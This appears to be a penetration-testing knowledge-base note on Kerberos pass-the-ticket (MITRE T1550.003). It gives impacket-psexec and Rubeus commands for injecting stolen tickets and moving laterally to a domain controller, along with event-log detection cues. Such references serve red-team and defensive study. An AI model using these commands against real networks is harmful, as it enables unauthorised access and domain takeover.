---
note_id: AD-5-05
title: "Pass-the-ticket"
type: technique
phase: lateral
mitre: [T1550.003]
impact_tier: standard
state_modifying: false
tools: [rubeus, mimikatz]
canvas_node_id: 4661a8786443
tags: [active-directory, technique, phase/lateral, mitre/T1550.003]
---

# Pass-the-ticket

**MITRE:** `T1550.003`  |  **Phase:** `lateral`  |  **Tools:** `rubeus`, `mimikatz`
> **Detection:** A 4769 with no preceding 4768 from that host.

---

### Affected object / attribute
**Kerberos ticket** (TGT/TGS) in a logon session.

### Concept (deep)
Inject a **TGT/TGS** into a session; no password/hash needed. Linux uses `KRB5CCNAME`; Windows uses `Rubeus ptt`/`kerberos::ptt`.

### Commands
```bash
# ── Linux PTT ────────────────────────────────────────────────────────
export KRB5CCNAME=/path/ticket.ccache
impacket-psexec -k -no-pass corp.local/admin@dc01.corp.local

# ── Windows Rubeus ──────────────────────────────────────────────────
Rubeus.exe ptt /ticket:doIF...
```

### Detection
**4768/4769** from a host that did not perform the initial auth; anomalous ticket lifetimes.

---

## Connections
- **Parent MOC:** [[05 - Lateral Movement]]
- **Upstream / Prerequisites:** [[M4 - Tier-0 - Domain Admin]] *(TGT/TGS)*
- **Downstream / Next Steps:** [[Fileless WMI event-subscription execution]] *(injected TGT)*, [[RDP lateral movement & session hijacking]] *(Restricted Admin)*
- **Related Concepts:** [[Overpass-the-hash]], [[Golden ticket]], [[Silver ticket]], [[Diamond ticket]]
- **Tools Used:** [[Rubeus]], [[mimikatz]]
- **Visual Map:** [[AD.canvas]]
